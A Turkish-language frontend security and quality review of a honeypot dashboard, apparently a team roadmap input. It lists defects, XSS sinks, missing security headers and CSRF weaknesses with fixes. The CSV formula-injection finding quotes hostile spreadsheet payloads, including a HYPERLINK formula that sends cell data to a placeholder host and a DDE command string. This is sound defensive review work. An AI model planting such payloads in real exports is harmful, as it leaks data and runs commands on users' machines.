# Frontend İncelemesi — Yol Haritası Girdisi

- Hazırlayan: Elif (Frontend)
- Kapsam: `frontend/` (React 18 UMD + Vite 5), ilgili backend handler'ları (`backend/internal/web/`)
- Yöntem: Yalnızca statik kod okuma. Kod dosyalarına dokunulmadı, build/npm install çalıştırılmadı (repo'da `package-lock.json` yok).
- Tarih: 2026-12-09

## Özet (5 satır)

1. Uygulama kodunda `innerHTML` / `dangerouslySetInnerHTML` kullanılmıyor; React'in kaçışlaması saldırgan verisini büyük ölçüde güvenli gösteriyor. Asıl XSS yüzeyi, vendored globe.gl'nin tooltip'i (string label `innerHTML` olarak basılıyor) ve düz HTTP ile alınan GeoIP verisi.
2. Analyze > Payloads sekmesi, FTP ile yakalanan her payload'da tanımsız `details` değişkeni yüzünden çöküyor. ErrorBoundary olmadığı için tüm SPA beyaz ekrana düşüyor. `AnimatedCounter` da hook kuralını ihlal ettiği için benzer bir çökme riski taşıyor.
3. Saldırgan verisi (kullanıcı adı, parola, komut) içeren istemci tarafı CSV dışa aktarımında formula injection koruması yok.
4. "Canlı" akış aslında polling: Live 1,5 sn'de bir 150 olayı, Dashboard 5 sn'de bir 1000 olayı (details ile birlikte) baştan çekiyor. Sekme gizliyken de çalışıyor, istekler üst üste binebiliyor, hatalar sessizce yutuluyor ve 7/30 günlük grafikler 1000 olay sınırı yüzünden yanlış.
5. nginx'te CSP ve diğer güvenlik başlıkları yok, TLS yok (cookie hiç `Secure` olmuyor). CSRF token'ı oturuma bağlı değil, build tekrarlanabilir değil (lock dosyası yok, Node 18 EOL).

Önem ölçeği: Kritik > Yüksek > Orta > Düşük. Efor: S (≤1 gün), M (2–5 gün), L (>1 hafta).

---

## Kritik

### E-01 — Payloads sekmesi tanımsız `details` yüzünden çöküyor (tüm SPA'yı düşürüyor)
- **Önem:** Kritik (işlevsel) · **Efor:** S
- **Konum:** `frontend/src/components/Analyze.js:911, 921, 922, 923, 924`
- **Açıklama:** `evt.filename || details.filename`, `evt.download_url || details.download_url` gibi ifadelerdeki `details` hiçbir yerde tanımlı değil. Sol taraf falsy olduğunda `ReferenceError` fırlıyor. FTP üzerinden yakalanan payload olaylarında `download_url` alanı hiç yok (`backend/internal/services/tcp/ftp.go:442-455`), bu yüzden 924. satır **her FTP payload'ında** hata veriyor. `file_size: 0` gibi durumlar da aynı sonucu doğurur. ErrorBoundary olmadığı için (bkz. E-02) tüm uygulama beyaz ekrana düşüyor. "Direct Upload (FTP)" dalına da hiç ulaşılamıyor.
- **Öneri:** `const details = (evt.details && typeof evt.details === "object") ? evt.details : {};`. Uzun vadede backend `formatEventMap` (overview_handlers.go:420-427) içindeki "details'i üst seviyeye düzleştirme" davranışı netleştirilmeli (bkz. E-17).

### E-02 — ErrorBoundary yok
- **Önem:** Kritik · **Efor:** S
- **Konum:** `frontend/src/components/App.js:104`, `src/main.js:5` (repo genelinde `componentDidCatch`/`getDerivedStateFromError` yok)
- **Açıklama:** Tek bir bileşendeki render hatası (E-01, E-03, E-18) tüm paneli boş sayfaya çeviriyor. Saldırı anında operatörün paneli kaybetmesi kabul edilemez.
- **Öneri:** Sayfa düzeyinde ErrorBoundary (`AppLayout` içinde `pageNode`'u sarmalayan) ve "Bu bölüm yüklenemedi, yeniden dene" kartı. Ayrıca kritik paneller (harita, TI, tablo) için ayrı ayrı boundary.

---

## Yüksek

### E-03 — `AnimatedCounter` koşullu hook kullanıyor ve IP'yi sayıya çeviriyor
- **Önem:** Yüksek · **Efor:** S
- **Konum:** `frontend/src/components/Core.js:45-49` (erken `return` sonrası `useState`/`useRef`/`useEffect`), `frontend/src/components/Logs.js:484`
- **Açıklama:**
  - `parseInt("203.0.113.9")` → `203`. Logs sayfasındaki "Most Suspicious IP" kartı IP yerine **203'e kadar sayan bir sayaç** gösteriyor (yanlış veri).
  - Değer `"-"` (NaN, hook yok) iken `"203.0.113.9"` (hook var) olunca React "Rendered more hooks than during the previous render" hatası veriyor. İlk saldırgan göründüğü anda Logs sayfası çöküyor (E-02 ile birlikte tüm SPA).
- **Öneri:** Hook'ları koşulsuz çağırmak; yalnızca `typeof value === "number"` veya `/^\d+$/` olduğunda animasyon yapmak; `MetricCard`'a `animate` prop'u eklemek. eslint-plugin-react-hooks eklemek (E-27).

### E-04 — XSS: globe.gl nokta etiketi `innerHTML` ile basılıyor; GeoIP verisi düz HTTP'den geliyor
- **Önem:** Yüksek · **Efor:** S
- **Konum:** `frontend/src/components/Core.js:632` (etiket string'i), `Core.js:640` (`.pointLabel('name')`). Vendor: `public/vendor/globe.gl.js` (v2.46.1), içinde `tooltipEl.html(e.content)`. Veri kaynağı: `backend/internal/web/utils.go:247` (`http://ip-api.com/batch`) ve `overview_handlers.go:595-602` (`city`, `country`).
- **Açıklama:** `name` alanı `city`, `country` ve `ip` değerlerinin kaçışlanmadan birleştirilmesiyle oluşuyor. globe.gl string içeriği HTML olarak yerleştiriyor. `src_ip` soketten geldiği için güvenli, ancak `city`/`country` bir dış servisten **şifresiz HTTP** ile alınıyor. Yol üzerindeki bir MITM ya da zehirlenmiş bir GeoIP cevabı panel origin'inde stored XSS'e yol açar. Cookie HttpOnly olsa da XSS `/api/csrf` üzerinden token alıp admin işlemleri (whitelist'e ekleme, kullanıcı oluşturma) yapabilir.
- **Öneri:** `pointLabel` için bir fonksiyon verip `document.createElement` + `textContent` ile oluşturulmuş bir DOM düğümü döndürmek (globe.gl HTMLElement kabul ediyor) ya da en azından HTML-escape uygulamak. Backend tarafında GeoIP için HTTPS sağlayıcıya ya da yerel MaxMind DB'ye geçmek (backend ekibine iletilecek). CSP (E-07) ek savunma katmanı sağlar.

### E-05 — CSV dışa aktarımında formula injection
- **Önem:** Yüksek · **Efor:** S
- **Konum:** `frontend/src/components/Analyze.js:302-314` (credentials: username, password, summary), `Analyze.js:345-358` (timeline: summary, username, password, command)
- **Açıklama:** Değerler yalnızca çift tırnakla sarılıyor. Saldırganın SSH/FTP/HTTP'ye gönderdiği `=HYPERLINK("http://x/?"&A1)`, `=cmd|' /C calc'!A0`, `+`, `-`, `@` ile başlayan kullanıcı adı veya parolalar Excel/LibreOffice'te formül olarak çalışır. Honeypot'ta bu alanlar tanım gereği saldırgan kontrolünde. (Backend IOC CSV'si `analyze_handlers.go:336-347` yalnızca IP, servis ve olay tipi içerdiği için düşük riskli.)
- **Öneri:** `=`, `+`, `-`, `@`, `\t` ve `\r` ile başlayan hücrelerin başına `'` eklemek; CRLF satır sonu ve UTF-8 BOM kullanmak; ortak bir `toCsv()` yardımcı fonksiyonu yazmak. Aynı korumayı backend IOC CSV'sine de uygulamak.

### E-06 — Dashboard her 5 sn'de 1000 olayı çekiyor; 7/30 günlük grafikler yanlış
- **Önem:** Yüksek (performans ve veri doğruluğu) · **Efor:** M
- **Konum:** `frontend/src/components/Dashboard.js:11, 16, 32-47`. Backend: `overview_handlers.go:721-724` (`limit=-1` → 1000), `overview_handlers.go:416-418` (olay başına `ResolveMAC`)
- **Açıklama:** Timeline, risk modeli, peak hour ve "events/min" istemcide son 1000 olaydan hesaplanıyor. Yoğun bir honeypot'ta 1000 olay birkaç dakikayı kapsar, dolayısıyla "Weekly/Monthly" grafikleri ve "Last 24h" kartları **sessizce yanlış** sonuç veriyor. Her 5 sn'de büyük bir JSON (details dahil) çekiliyor, ardından `useMemo` kullanılmadan üç ayrı tam tarama yapılıyor. Dashboard'da gösterilen tablo ise yalnızca 10 satır.
- **Öneri:** Toplulaştırmayı sunucuda yapmak: `/api/stats/timeline?range=day|week|month` ve `/api/stats/risk` (backend ile ortak iş). Dashboard'ın `limit=10` ile çalışması. Hesaplamaların `useMemo` ile önbelleğe alınması.

### E-07 — nginx'te CSP ve güvenlik başlıkları yok; TLS yok, cookie hiçbir zaman `Secure` olmuyor
- **Önem:** Yüksek · **Efor:** M
- **Konum:** `frontend/nginx.conf:1-40` (hiç `add_header` yok, yalnızca `listen 80`), `backend/internal/web/server.go:135-142` (başlıklar yalnızca backend yanıtlarında), `backend/internal/web/auth_handlers.go:97` (`Secure` değeri `X-Forwarded-Proto`'ya bağlı ama nginx bu başlığı göndermiyor)
- **Açıklama:** HTML sayfaları nginx'ten `X-Frame-Options`/`frame-ancestors` olmadan sunuluyor, yani panel clickjacking'e açık. CSP olmadığı için E-04 türü hatalar doğrudan istismar edilebilir. Referrer-Policy olmadığından E-14'teki gibi dış linklerde panel URL'si sızıyor. HSTS da yok.
- **CSP uyumluluğu (kod okunarak doğrulandı):** Uygulama inline `<script>` kullanmıyor (theme-loader harici dosya, iyi). React'in `style` prop'u CSSOM üzerinden çalıştığı için `style-src` engeline takılmıyor. Ancak globe.gl'nin float-tooltip bileşeni `<style>` enjekte ediyor, `login.html` inline `style=` attribute'u kullanıyor ve favicon `data:` URI. Worker/blob kullanımı build sonrası doğrulanmalı.
- **Öneri (başlangıç politikası):**
  `default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; connect-src 'self'; worker-src 'self' blob:; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'`
  Ek başlıklar: `Referrer-Policy: no-referrer`, `X-Content-Type-Options: nosniff`, `Permissions-Policy`. Önce `Content-Security-Policy-Report-Only` ile denenmeli. TLS terminasyonu yapılmalı, `proxy_set_header X-Forwarded-Proto $scheme;` eklenmeli ve HSTS açılmalı.

---

## Orta

### E-08 — Live sayfası gerçek bir akış değil: 1,5 sn polling, tüm liste her seferinde yeniden çiziliyor
- **Önem:** Orta · **Efor:** M
- **Konum:** `frontend/src/components/Live.js:10-24` (`/api/events?limit=150`, 1500 ms), `Live.js:193-271` (`key: idx`, her satırda büyük string birleştirme), `Live.js:258` (`JSON.stringify(event)` yedek yolu)
- **Açıklama:** Dizi 150 ile sınırlı olduğu için sınırsız büyümüyor (olumlu). Ancak her yanıt diziyi tamamen değiştiriyor ve `key=idx` olduğu için yeni bir olay geldiğinde 150 satırın hepsi yeniden render ediliyor. Durdurma, otomatik kaydırma kontrolü, filtre ve arama yok. `data_hex`, SQL `query` gibi çok uzun saldırgan string'leri kesilmiyor (layout bozuluyor, render maliyeti artıyor). Açık her sekme sunucuya saniyede yaklaşık 0,67 istek gönderiyor, her istekte 150 olay için `ResolveMAC` çalışıyor.
- **Öneri:** SSE'yi (`/api/alerts/stream`, ya da yeni bir `/api/events/stream`) olay bazında kullanmak; `id` üzerinden artımlı ekleme (`since_id`) ve halka tampon (ör. 500); `key=event.id`; `React.memo` ile satır bileşeni; Pause/Resume ve "yeni olaylar (N)" rozeti; uzun alanlarda ~300 karakterde kırpma ve "devamını göster"; çok büyük listeler için sanallaştırma.

### E-09 — `usePolling`: üst üste binen istekler, sıra dışı yanıtlar, yutulan hatalar, gizli sekmede çalışma
- **Önem:** Orta · **Efor:** S
- **Konum:** `frontend/src/utils.js:548-565`
- **Açıklama:** `setInterval` önceki isteğin bitmesini beklemiyor; yavaş bir backend'de istekler birikir. `AbortController` yok. Logs'ta filtre değiştiğinde eski yanıt yeniden sonra gelirse tablo yanlış filtreyi gösterir. Hatalar `.catch(() => null)` ile sessizce yutuluyor. `document.visibilityState` kontrol edilmiyor ve hata durumunda backoff yok.
- **Öneri:** `setTimeout` zinciri (bir istek bittiğinde bir sonrakini planlamak), unmount ve deps değişiminde `AbortController.abort()`, `visibilitychange` olayında durdurup sekmeye dönünce hemen yenileme, hatada üstel backoff ve hook'tan `{ error, lastUpdated }` döndürmek.

### E-10 — Bağlantı ve hata durumu görünmüyor; "Live" rozeti her zaman yanıyor
- **Önem:** Orta · **Efor:** S
- **Konum:** `frontend/src/components/Dashboard.js:63` (sabit "Live" rozeti), `utils.js:552` (hata yutma), `Analyze.js:46-52` (sessiz yutma)
- **Açıklama:** Backend düştüğünde Dashboard eski veriyi göstermeye ve "Live" rozetini yakıp söndürmeye devam ediyor. Operatör izlemenin durduğunu fark etmiyor.
- **Öneri:** Global bağlantı göstergesi (Bağlı / Yeniden bağlanıyor / Çevrimdışı ve "son güncelleme: 12 sn önce"); veri bayatlayınca rozetin griye dönmesi; panel düzeyinde hata kartı ve "Tekrar dene" butonu.

### E-11 — NotificationBell her sayfa geçişinde yeniden mount oluyor; MutationObserver tüm `body`'yi izliyor; SSE hataları ele alınmıyor
- **Önem:** Orta · **Efor:** M
- **Konum:** `frontend/src/components/Core.js:251-277` (portal hedefi her sayfanın kendi topbar'ında; `observe(document.body, {subtree:true})`), `Core.js:325-346` (`new EventSource`, `onerror` yok). Backend: `alert_streamer.go:184-228` (oturum yalnızca bağlantı anında kontrol ediliyor)
- **Açıklama:** Her sayfa kendi `.topbar-icons-slot`'unu oluşturduğu için Bell her navigasyonda unmount/mount oluyor ve EventSource kapanıp yeniden açılıyor. Bu arada gelen uyarılar kaybolabiliyor (sunucudaki `lastID` global). Live sayfası 1,5 sn'de bir DOM'u değiştirdiğinden MutationObserver callback'i sürekli `querySelector` çalıştırıyor. Oturum süresi dolduğunda EventSource 401 alıp sessizce kalıcı olarak kapanıyor. Tersine, logout sonrasında açık kalan bir akış sunucu tarafında oturum yeniden doğrulanmadığı için yayın almaya devam ediyor.
- **Öneri:** Topbar'ı `AppLayout`'a taşıyıp sayfaların yalnızca başlık ve aksiyon vermesi (portal ve observer'a gerek kalmaz). EventSource'u tek bir context/provider'da tutmak, `onerror` ile durum göstermek ve yeniden bağlanmak; `Last-Event-ID`/`id:` desteği eklemek. Backend: ping döngüsünde oturumu periyodik doğrulamak.

### E-12 — Her olay "Critical Alert" ve toast olarak gösteriliyor; uyarılar logout sonrası localStorage'da kalıyor
- **Önem:** Orta · **Efor:** S
- **Konum:** `frontend/src/components/Core.js:331-340` (her mesaj için toast), `Core.js:510` ("aggregated" olmayan her şey "Critical Alert"), `Core.js:313-323` (localStorage), `common.js:204-212` (logout localStorage'ı temizlemiyor), `Core.js:508, 516` (index tabanlı key ve silme). Backend: `alert_streamer.go:145-157` (src_ip içeren her olay uyarıya dönüşüyor)
- **Açıklama:** Port taramaları ve bağlantı olayları sürekli toast üretiyor (alarm yorgunluğu). Saldırgan verisi (IP, özet) paylaşılan bir makinede logout sonrasında ve kullanıcılar arasında saklanmaya devam ediyor. Liste başına yeni uyarı eklenirken index ile silme yapıldığında yanlış öğe silinebiliyor. "Mark all as read" listeyi temizlemiyor ve sekmeler arasında senkronizasyon yok.
- **Öneri:** Önem seviyesi (severity) alanı ve kurala dayalı uyarılar (backend); toast'ları yalnızca yüksek önemde göstermek ve throttle etmek; logout'ta `honeypot_alerts` ve `honeypot_unread_count`'u silmek ya da `sessionStorage` kullanmak; uyarılara sunucu tarafı `id` vermek.

### E-13 — CSRF tasarımı: oturuma bağlı olmayan token, her POST'ta ek istek, sınırsız büyüyen map
- **Önem:** Orta · **Efor:** M (frontend ve backend)
- **Konum:** `frontend/src/common.js:3-20` (her POST öncesi `/api/csrf`), `backend/internal/web/server.go:145` (`/api/csrf` kimlik doğrulamasız), `overview_handlers.go:52-66` (global map, her çağrıda O(n) temizlik), `server.go:81-88`
- **Açıklama:** Token herhangi bir oturuma bağlı değil; herkes bir token alıp 24 saat boyunca istediği oturumda kullanabiliyor. Şu anki pratik koruma, özel header'ın cross-site preflight gerektirmesinden ve `SameSite=Lax`'tan geliyor (token'dan değil). Kimlik doğrulamasız `/api/csrf` ile map şişirilebilir (DoS). Frontend'de token alımı başarısız olursa istek token'sız gidiyor ve "CSRF token missing" hatası alınıyor. `/api/session`, `SessionMiddleware` içinde olduğu için `authenticated:false` dalına hiç ulaşılmıyor (`auth_handlers.go:139-148`; ölü kod, 401 akışı yine de çalışıyor).
- **Öneri:** Login yanıtında oturuma bağlı bir token (ya da double-submit cookie); frontend'in token'ı bir kez alıp önbelleğe koyması ve 403 gelirse yenileyip tekrar denemesi. Backend tarafında `/api/csrf`'i oturum arkasına almak ve map'e boyut sınırı koymak.
- **Olumlu tespitler:** Oturum token'ı `HttpOnly` cookie'de tutuluyor, JS ya da localStorage'da yok. 401 alındığında `/login`'e yönlendiriliyor (`common.js:37-40`). Logout sunucu tarafında oturumu siliyor.

### E-14 — Saldırganın indirme URL'si tıklanabilir link olarak gösteriliyor
- **Önem:** Orta (şu an gizli bir risk) · **Efor:** S
- **Konum:** `frontend/src/components/Analyze.js:935` (`h("a", { href: downloadUrl, target: "_blank" })`)
- **Açıklama:** React 18.3.1 `javascript:` URL'lerini yalnızca uyarıyla geçiriyor, engellemiyor. Bugün backend şemayı kısıtladığı için doğrudan XSS yok: `http.go:442-452` URL'yi `http(s)/ftp/tftp` öneki üzerinden çıkarıyor, `payload_fetch.go:114` yalnızca http(s) URL'leri getiriyor ve `captured_payload` yalnızca veri geldiğinde loglanıyor. Yine de bu bir sink; backend'deki bir değişiklik doğrudan XSS'e dönüşebilir. Ayrıca operatörün yanlışlıkla canlı bir zararlı yazılım URL'sine tıklaması operasyonel bir risk (operatör IP'si saldırgana gider, Referer sızar).
- **Öneri:** URL'yi defang edilmiş metin olarak göstermek (`hxxp://example[.]com`) ve yanına "kopyala" butonu koymak. Link kalacaksa `^https?:` allowlist'i ve `rel="noopener noreferrer"` kullanmak.

### E-15 — Logs: her tuş vuruşunda istek, filtre değişiminde çift istek, filtreler URL'de tutulmuyor
- **Önem:** Orta · **Efor:** S
- **Konum:** `frontend/src/components/Logs.js:322` (deps'te `filters.search`), `Logs.js:325-327` (`setCurrentPage(1)` ikinci bir fetch tetikliyor), `Logs.js:540-545`
- **Açıklama:** Her harf için 5 kolon üzerinde `ILIKE` sorgusu çalışıyor (`overview_handlers.go:380-391`). E-09 ile birleşince sıra dışı yanıtlar oluşuyor. Sayfa yenilendiğinde ya da link paylaşıldığında filtreler kayboluyor.
- **Öneri:** Arama için 300 ms debounce ya da yalnızca "Apply" ile tetikleme; filtre ve sayfa durumunu tek bir state/reducer'da tutmak; `URLSearchParams` ile adres çubuğuyla senkronize etmek.

### E-16 — Analyze sekmeleri hiç yenilenmiyor ("Real-time" ifadesi yanıltıcı)
- **Önem:** Orta · **Efor:** S
- **Konum:** `frontend/src/components/Analyze.js:83, 101, 119` (`length > 0` koruması), `Analyze.js:696-700` (`setTimeout` ile "Refresh" hilesi), metinler `849`, `894`, `987`
- **Açıklama:** Credentials, Payloads ve Tarpit sekmeleri ilk açılışta bir kez yükleniyor; yeni veri ancak sayfa yenilenince geliyor. Sabit `limit=200/500` dışında sayfalama yok.
- **Öneri:** Sekme bazında `usePolling` (E-09 düzeltmesiyle), açık "Yenile" butonu, sunucu taraflı sayfalama ve toplulaştırma (Top-N parolalar backend'de hesaplanmalı).

### E-17 — API tip uyumu sorunları
- **Önem:** Orta · **Efor:** M
- **Konum ve açıklama:**
  - `Profiles.js:132` `current.description` okuyor, ancak `ProfileDetail` yalnızca `name`, `display_name` ve `services` içeriyor (`overview_handlers.go:24-28`). Bu yüzden ekranda her zaman "No description available." yazıyor. Profil seçicide servis listesi de gösterilmiyor.
  - `/api/services/toggle` başarısızlıkta da HTTP 200 ve `{"ok": false}` dönüyor (`management_handlers.go:83`). Frontend `ok` alanına bakmadığı için "X started" başarı toast'ı gösteriyor (`Profiles.js:175-179`).
  - `summary.avg_abuse_score` bazen `"N/A"` (string), bazen `int` dönüyor (`overview_handlers.go:248-251`). Frontend `typeof` kontrolüyle doğru ele alıyor (`Core.js:751`), ancak sözleşme `number | null` olmalı. Saldırgan bazında `abuse_score: null` doğru şekilde N/A gösteriliyor (`Core.js:786-789`, olumlu).
  - `events` boş olduğunda Go nil slice'ı `null` olarak serileştiriyor (`overview_handlers.go:643, 667`; `attackers` için de aynı durum, `:254`). Mevcut bileşenler `|| []` veya `Array.isArray` ile koruma yapıyor, ancak sözleşmede `[]` garanti edilmeli.
  - `formatEventMap`, `details` içindeki anahtarları üst seviyeye kopyalıyor (`overview_handlers.go:420-427`). Saldırgan etkisindeki ya da servis tarafından üretilen anahtarlar (`details`, `profile`, `src_mac`) üst seviye alanlarla çakışabiliyor. Örneğin payload olaylarında `details` alanı `scanDetails` ile eziliyor. Frontend hem `evt.x` hem `evt.details.x` okuyor (E-01'in kök nedeni).
  - `Analyze.js:554` `countryCode` alanını arıyor, oysa backend `country_code` döndürüyor (yedek yol doğru çalışıyor, ölü kod).
  - Zaman damgası formatı `"YYYY-MM-DD HH:MM:SS UTC"`, ISO 8601 değil. `parseEventTime` bunu string replace ile çeviriyor (`utils.js:152-159`); Analyze'da ise ham hâli gösteriliyor (E-23).
- **Öneri:** Ortak bir API şeması (OpenAPI ya da JSON Schema) ve JSDoc/TypeScript tipleri; Go tarafında tipli response struct'ları (map yerine); olay modelinde `details` alanını düzleştirmeden sabit tutmak.

### E-18 — Dashboard null güvenliği
- **Önem:** Orta · **Efor:** S
- **Konum:** `frontend/src/components/Dashboard.js:29, 34-35`
- **Açıklama:** `parseEventTime(event.timestamp).getTime()` ifadesinde parse başarısız olursa `null.getTime()` hatası oluşuyor. `generated_at` eksik olursa `timelineReference` null kalıyor ve aynı hata çıkıyor. ErrorBoundary olmadığı için Dashboard tamamen çöküyor.
- **Öneri:** Null kontrolleri ve `timelineReference || new Date()`.

---

## Düşük

### E-19 — Build ve bağımlılık hijyeni; vendored kütüphaneler
- **Önem:** Düşük–Orta · **Efor:** M
- **Konum:** `frontend/Dockerfile:2-5` (`node:18-alpine`, Node 18 Nisan 2025'te EOL oldu; `npm install` lock dosyası olmadan çalışıyor), `Dockerfile:9` (`nginx:alpine` sürümü sabitlenmemiş), `package.json:11-18` (`react`/`react-dom` bağımlılıkları kullanılmıyor, uygulama `public/vendor` altındaki UMD dosyalarını `window.React` üzerinden kullanıyor; `@vitejs/plugin-react` JSX olmadığı için fiilen gereksiz), `vite.config.js:8` (dev sunucusu `0.0.0.0` adresine bağlanıyor)
- **Vendor durumu (dosya başlıklarından okundu):** React ve ReactDOM 18.3.1 (18 serisinin son sürümü; 19 serisi mevcut), globe.gl 2.46.1 (yaklaşık 1,8 MB, three.js ile birlikte paketlenmiş), dünya dokuları yaklaşık 1,8 MB. Sürüm manifesti, lisans dosyası ve bütünlük (SRI/hash) kaydı yok. globe.gl Settings dahil **tüm sayfalarda** yükleniyor (`index.html:16`).
- **Açıklama:** Build tekrarlanabilir değil ve bağımlılıklar güncellenmiyor. Vite 5 dev sunucusunun geçmişte `server.fs` bypass CVE'leri oldu; dev sunucusu ağa açık çalıştırılmamalı.
- **Öneri:** `package-lock.json` eklemek ve `npm ci` kullanmak; Node 22 LTS'e geçmek; base image'ları digest ile sabitlemek; React'i npm paketi olarak import edip vendor UMD dosyalarını kaldırmak (tek doğru kaynak); globe.gl'yi npm'den alıp `import()` ile yalnızca Dashboard'da lazy-load etmek; `npm audit` ve Renovate/Dependabot kullanmak; dev sunucusunu varsayılan olarak `localhost`'a bağlamak.

### E-20 — Modül seviyesinde global `mousemove`/`mouseout` dinleyicisi
- **Önem:** Düşük · **Efor:** S
- **Konum:** `frontend/src/utils.js:5-23`
- **Açıklama:** Her fare hareketinde `closest('.tilt-effect')` çalışıyor ve dinleyici hiç kaldırılmıyor. Dekoratif bir efekt için gereksiz maliyet; `prefers-reduced-motion` dikkate alınmıyor.
- **Öneri:** Efekti ilgili bileşene taşımak (cleanup ile) ya da CSS `:hover` ile yapmak; reduced-motion durumunda kapatmak.

### E-21 — Whitelist/Blacklist düzenleme atomik değil
- **Önem:** Düşük · **Efor:** S (backend'de update endpoint'i ile)
- **Konum:** `frontend/src/components/Settings.js:49-58, 285-294` (önce silme, sonra ekleme), `Settings.js:341-348` (önce whitelist'e ekleme, sonra blacklist'ten silme)
- **Açıklama:** İkinci istek başarısız olursa kayıt kayboluyor ya da iki listede birden kalıyor.
- **Öneri:** Backend'de `PUT /api/whitelist/{ip}` ve bir `move` endpoint'i (transaction içinde).

### E-22 — Erişilebilirlik
- **Önem:** Düşük–Orta · **Efor:** M
- **Konum:** `Dashboard.js:612-616` ve `Live.js:261-271` (yalnızca `onClick` olan `tr`/`div`, klavyeyle erişilemiyor), `Core.js:531-552` (drawer'da Esc ile kapatma, focus trap ve `role="dialog"` yok), `Core.js:456` (bell butonunda `aria-label` yok), `Analyze.js:1106-1141` (sekmelerde `role="tablist"`/`aria-selected` yok), `Core.js:421, 480` (dropdown'lar dışarı tıklayınca kapanmıyor)
- **Öneri:** `button` ya da `tabIndex=0` ve `onKeyDown`, dialog semantiği, ARIA sekme deseni, kontrast denetimi (özellikle light mode).

### E-23 — i18n ve tutarlılık
- **Önem:** Düşük · **Efor:** M
- **Konum:** Tüm metinler koda gömülü İngilizce; `Live.js:210` İngilizce satırın içinde Türkçe "(El sıkışması başlatıldı)" ifadesi geçiyor. `Analyze.js:743, 875, 929, 970, 1033` ham UTC zaman damgası gösterirken diğer sayfalar `formatTimestamp` ile yerel saat gösteriyor.
- **Öneri:** Hafif bir i18n katmanı (sözlük ve `t()`), TR/EN; tek bir tarih formatlayıcı ve kullanıcı tercihine göre UTC/yerel saat seçimi.

### E-24 — Saldırgan string'lerinde görünmez/yön değiştiren karakterler ve aşırı uzunluk
- **Önem:** Düşük · **Efor:** S
- **Konum:** `Live.js:213-254`, `Analyze.js:755-757, 796, 830, 878-879`, `Dashboard.js:623`
- **Açıklama:** React HTML'i kaçışlıyor, ancak U+202E (RTL override), sıfır genişlikli karakterler, ANSI escape kodları ve kontrol karakterleri olduğu gibi gösteriliyor. Bu, kullanıcı adı veya komutlarda görsel aldatmaya (ör. dosya uzantısı sahteciliği) yol açabilir. Çok uzun değerler tabloları bozuyor.
- **Öneri:** Kontrol ve bidi karakterlerini görünür hâle getiren bir `displaySafe()` yardımcı fonksiyonu (`‮` → `⟨U+202E⟩`), kırpma ve tooltip, `word-break: break-all`.

### E-25 — Login sayfasında zorunlu 1,8 sn'lik splash ekranı
- **Önem:** Düşük · **Efor:** S
- **Konum:** `frontend/src/login.js:21-27`
- **Açıklama:** Her login'de 1,8 sn bekleme oluşuyor; `prefers-reduced-motion` desteği yok.
- **Öneri:** Kısaltmak, oturum başına bir kez göstermek ya da reduced-motion durumunda atlamak.

### E-26 — Test, lint ve tip kontrolü yok
- **Önem:** Düşük–Orta · **Efor:** M
- **Konum:** `frontend/package.json:6-10` (yalnızca `dev`/`build`/`preview` script'leri)
- **Açıklama:** E-01 (tanımsız değişken) ve E-03 (hook kuralı) ESLint'in (`no-undef`, `react-hooks/rules-of-hooks`) otomatik yakalayacağı hatalar.
- **Öneri:** ESLint (react-hooks eklentisiyle), `// @ts-check` ve JSDoc ya da kademeli TypeScript, Vitest ile `utils.js` için birim testleri, Playwright ile duman testi (sayfalar çökmeden açılıyor mu).

### E-27 — System sayfası 5 sn'de bir `/api/settings` çekiyor (backend her seferinde `df` çalıştırıyor)
- **Önem:** Düşük · **Efor:** S
- **Konum:** `frontend/src/components/Settings.js:513`, `backend/internal/web/management_handlers.go:619`
- **Öneri:** Aralığı 15–30 sn'ye çıkarmak, sekme gizliyken durdurmak (E-09).

---

## XSS Yüzey Envanteri (madde 1 için özet tablo)

| Veri | Nerede render ediliyor | Durum |
|---|---|---|
| username / password / command / query / SQL | `Live.js:213-254`, `Analyze.js:755-757, 878-879`, `Analyze.js:796, 830` | React text node, güvenli (E-24 görsel aldatma riski hariç) |
| summary / path / error | `Dashboard.js:623` (`summarizeEvent`), `Core.js:520`, `Analyze.js:748, 1036`, toast `common.js:157` (`textContent`) | Güvenli |
| Ham olay JSON'u | `Core.js:548` (`<pre>` içinde `JSON.stringify`), `Live.js:258` | Güvenli |
| rdns / ASN / org / cloud / city / country (TI) | `Core.js:800-819` (text ve `title` attribute), `Analyze.js:607, 649` | Güvenli |
| city / country / ip (harita tooltip'i) | `Core.js:632, 640` → globe.gl `innerHTML` | **Güvensiz (E-04)** |
| download_url | `Analyze.js:935` (`href`) | **Gizli sink (E-14)** |
| Credentials/Timeline CSV | `Analyze.js:302-314, 345-358` | **Formula injection (E-05)** |
| IOC CSV (backend) | `analyze_handlers.go:336-347` | Düşük risk (saldırgan string'i içermiyor) |
| Uyarılar (localStorage) | `Core.js:313-323` | XSS yok, veri saklanmaya devam ediyor (E-12) |

Uygulama kodunda `innerHTML`, `dangerouslySetInnerHTML`, `insertAdjacentHTML`, `eval` ve `new Function` kullanılmıyor (grep ile doğrulandı).

---

## Kullanılabilirlik: Mevcut Durum ve İyileştirme Fikirleri

**Mevcut:** Logs'ta servis, tip ve alan bazlı arama ile sunucu taraflı sayfalama var. Dark/light mod ve 6 renk teması var. Analyze'da JSON/CSV ve IOC CSV/STIX dışa aktarımı var. Skeleton yükleme ekranları ve temel boş durum mesajları var.

**Eksikler ve fikirler (öncelik sırasıyla):**
1. **Global bağlantı ve tazelik göstergesi** ve panel düzeyinde hata kartları (E-10).
2. **Gerçek canlı akış**: SSE, Pause/Resume, "N yeni olay" rozeti, servis/tip/IP filtresi, yalnızca kimlik bilgisi veya komut olaylarını gösterme anahtarı (E-08).
3. **Logs**: tarih aralığı seçici (son 1 sa / 24 sa / 7 g / özel), kolon bazlı sıralama, filtrelenmiş sonucu CSV/JSON olarak dışa aktarma (sunucu taraflı ve formula korumalı), filtrelerin URL'de tutulması, kaydedilmiş aramalar.
4. **IP pivotu**: herhangi bir IP'ye tıklayınca saldırgan profil çekmecesi açılması (TI, zaman çizelgesi, kimlik bilgileri, payload'lar ve tek tıkla blocklist/whitelist işlemi). Şu an IP seçimi yalnızca Analyze'daki dropdown ile ve sadece top attacker'lar için mümkün.
5. **Uyarı merkezi**: severity, okundu/okunmadı durumu, kalıcı sunucu tarafı geçmişi, sessize alma kuralları.
6. **Harita**: listede veya haritada bir noktaya tıklayınca IP pivotu; zaman aralığı seçimi; WebGL desteklenmiyorsa 2D yedek görünüm; harita olmayan sayfalarda globe.gl yüklememek.
